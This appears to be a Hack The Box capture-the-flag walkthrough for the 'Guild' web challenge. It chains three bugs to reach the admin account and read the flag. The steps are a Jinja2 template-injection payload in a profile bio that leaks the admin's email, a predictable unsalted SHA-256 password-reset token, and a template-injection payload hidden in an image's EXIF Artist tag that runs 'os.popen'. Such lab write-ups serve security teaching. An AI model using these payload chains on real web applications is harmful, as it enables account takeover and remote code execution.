# HTB: Guild (Web)

**Goal:** Get `admin` access and read `flag.txt` using 3 simple bugs chained together.

**Tools:** Browser / Burp Suite, `exiftool`, `sha256sum`

---

## Quick Overview
1. Upload any image at `/verification` to unlock `/profile`.
2. Use SSTI in `/profile` bio to leak `admin`'s email.
3. Reset `admin`'s password using a predictable SHA-256 link.
4. Upload an image with an SSTI payload in its EXIF `Artist` tag and click **Verify** as `admin` to get RCE & the flag.

---

### Step 1: Unlock `/profile`
1. Register an account and log in.
2. Go to `/verification` and upload any normal `.jpg` or `.png` image.
3. You'll see a message saying *"please wait until our Guild Master verifies you"*.
4. Even though you're not verified yet, `/profile` is now unlocked.

---

### Step 2: Leak `admin` Email (SSTI in Bio)
The `/user/<link>` page renders your `bio` with Jinja2. It blocks RCE keywords (`__`, `class`, `os`, `[`, `]`), **but allows `{{ }}` and `User`**.

1. Go to `/profile` and set your **bio** to:
   ```jinja2
   {{ User.query.filter_by(username="admin").first().email }}
   ```
2. Visit `/getlink` to generate your share link.
3. Open `/user/<your_username>`.

**Result:** The page prints `admin`'s email (e.g. `<hex>@master.guild`).

---

### Step 3: Take Over `admin` Account
`/forgetpassword` creates the reset token by just hashing the email with SHA-256 (no random token or salt):

1. Submit `admin`'s leaked email on `/forgetpassword`.
2. Generate the same reset hash locally:
   ```bash
   echo -n "<admin_email>" | sha256sum
   ```
3. Visit `/changepasswd/<sha256_hash>` and set a new password.
4. Log in as `admin` at `/login`.

**Result:** You are now `admin` and can access `/admin`.

---

### Step 4: Get RCE & Flag (EXIF `Artist` Tag)
When `admin` clicks **Verify** (`POST /verify`), the server reads the image's EXIF `Artist` tag and renders it with Jinja2 **without any filter**.

1. Add the payload to a JPG image's `Artist` tag:
   ```bash
   exiftool -Artist='{{ cycler.__init__.__globals__.os.popen("cat flag.txt").read() }}' image.jpg
   ```
2. Register a second account (if your first account is already used) and upload `image.jpg` at `/verification`.
3. Log back in as `admin`, go to `/admin`, and click **Verify** on that image.

**Result:** The response prints `Verified! <flag>`.
